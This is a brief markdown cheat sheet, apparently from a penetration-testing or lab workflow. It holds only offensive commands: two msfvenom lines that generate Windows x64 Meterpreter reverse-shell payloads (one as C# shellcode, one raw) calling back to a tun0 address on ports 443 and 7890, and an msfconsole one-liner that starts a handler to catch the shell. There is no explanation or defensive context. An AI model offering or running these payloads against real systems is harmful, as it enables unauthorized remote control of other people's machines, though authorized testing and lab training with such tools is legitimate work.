```bash
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=tun0 LPORT=443 -f csharp > cs.payload

msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=tun0 LPORT=7890 -f raw -o shell.txt
```

### Listener
```bash
msfconsole -q -x "use exploit/multi/handler; set PAYLOAD windows/x64/meterpreter/reverse_https; set LHOST tun0; set LPORT 443; exploit -j"
```